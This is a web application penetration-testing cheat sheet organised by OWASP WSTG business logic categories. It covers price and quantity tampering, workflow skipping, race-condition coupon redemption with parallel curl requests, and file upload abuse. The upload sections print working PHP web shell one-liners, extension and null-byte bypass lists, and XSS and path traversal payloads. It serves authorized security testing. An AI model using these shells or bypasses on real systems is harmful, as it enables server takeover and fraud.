# Business Logic Testing — WSTG-BUSL (00–09)

Business logic flaws cannot be found by automated scanners. They require understanding the application's intended behavior and creatively abusing it.

## BUSL-01: Data Validation

### Test
- **Bypass client-side validation** — modify requests via proxy after JS validation
- **Boundary values:** negative numbers, zero, extremely large values
- **Type confusion:** string where integer expected, array where string expected
- **Currency manipulation:** change price, quantity, discount values in requests
- **Negative quantity:** order -1 items → refund?

### Examples
```
# Price manipulation
POST /cart/add
item_id=123&quantity=1&price=0.01   (modify price in request)

# Negative values
POST /transfer
amount=-500&to=attacker_account     (reverse transfer direction)

# Integer overflow
POST /purchase
quantity=99999999999                (cause integer overflow)
```

---

## BUSL-02: Forge Requests

### Test
- Replay legitimate requests with modified values
- Skip steps in multi-step processes
- Submit requests out of order
- Modify hidden fields, JSON payloads
- Change request method (GET ↔ POST)

---

## BUSL-03: Integrity Checks

### Test
- Modify data in transit (prices, quantities, checksums)
- Change transaction amounts between steps
- Tamper with signed data (JWT, HMAC) — test if signature is verified
- Modify encrypted cookies/tokens if pattern is detectable

### Common Targets
- Shopping cart totals between add-to-cart and checkout
- Transfer amounts in banking apps
- Vote counts, rating values
- Coupon/discount values

---

## BUSL-04: Process Timing / Race Conditions

### Test
- Send identical requests simultaneously (race condition)
- Exploit time-of-check to time-of-use (TOCTOU) gaps
- Use multi-threaded tools to submit concurrent requests

### Techniques
```bash
# Using curl in parallel
for i in $(seq 1 20); do
  curl -s -X POST https://target.com/redeem-coupon -d "code=ONCE123" &
done
wait

# Using Burp Intruder with null payloads, 50 threads
# Using Turbo Intruder for precise timing
```

### Common Race Condition Targets
- Coupon/promo code redemption (use once → use many)
- Money transfer (transfer $100 when balance is $100 → multiple transfers)
- Like/vote systems
- Account creation with unique constraint
- File upload processing

---

## BUSL-05: Function Use Limits

### Test
- API rate limiting — can you bypass by changing IP, user agent, session?
- Free trial abuse — create multiple accounts
- Feature limits — exceed quotas, credits, message limits
- Resource exhaustion — automated actions exceed intended use

---

## BUSL-06: Workflow Circumvention

### Test
- **Skip payment step:** go directly from cart to order confirmation
- **Bypass email verification:** access features before confirming email
- **Skip CAPTCHA:** submit to endpoint after CAPTCHA without solving
- **Jump checkout steps:** go from step 1 to step 4 directly
- **Password reset without verification:** skip identity verification
- **Age/compliance gates:** bypass verification pages

### Methodology
1. Map the complete workflow (step 1 → step 2 → ... → step N)
2. Try accessing each step directly
3. Try skipping intermediate steps
4. Try accessing the final step without completing prerequisites

---

## BUSL-07: Application Misuse Defenses

### Test
- Does the app detect and respond to scanning/brute force?
- Are there rate limits on sensitive operations?
- Is there WAF detection and blocking?
- Account lockout after suspicious activity?
- Alerting on anomalous behavior?

---

## BUSL-08: Unexpected File Types

### Test
Upload files with unexpected types where only certain types are expected:
```
Expected: .jpg, .png
Upload: .html, .svg, .php, .exe, .pdf, .docx

# Content-type manipulation
Upload .php file with Content-Type: image/jpeg

# Extension tricks
shell.php.jpg
shell.php%00.jpg
shell.PhP
shell.pHp
```

---

## BUSL-09: Malicious File Upload

### Web Shell Payloads
```php
<?php system($_GET['c']); ?>
<?php echo shell_exec($_GET['c']); ?>
```

### Test Vectors
- **Web shell:** upload and execute server-side code
- **Polyglot files:** valid image that is also valid PHP/JS
- **Oversized files:** denial of service
- **Filename manipulation:** `../../shell.php` (path traversal)
- **Content-type bypass:** change MIME type in request
- **Magic bytes:** prepend valid file header (GIF89a) to PHP shell
- **SVG with XSS:** `<svg onload=alert(1)>`
- **ZIP bomb:** highly compressed file that expands to fill disk
- **Metadata injection:** EXIF data with XSS payloads

### Bypass Techniques
```
# Extension bypass
shell.php → shell.php5, shell.phtml, shell.pht, shell.phar
shell.asp → shell.aspx, shell.ashx, shell.asmx
shell.jsp → shell.jspx, shell.jsw

# Double extension
shell.php.jpg
shell.jpg.php

# Null byte (older systems)
shell.php%00.jpg
shell.php\x00.jpg

# Case variation
shell.pHp, shell.PHP, shell.Php

# Content-type bypass (in multipart form)
Content-Type: image/jpeg  (for .php file)

# Magic bytes prepend
GIF89a<?php system($_GET['c']); ?>
```

### Tools
- Burp Suite file upload scanner
- fuxploider (file upload vulnerability scanner)
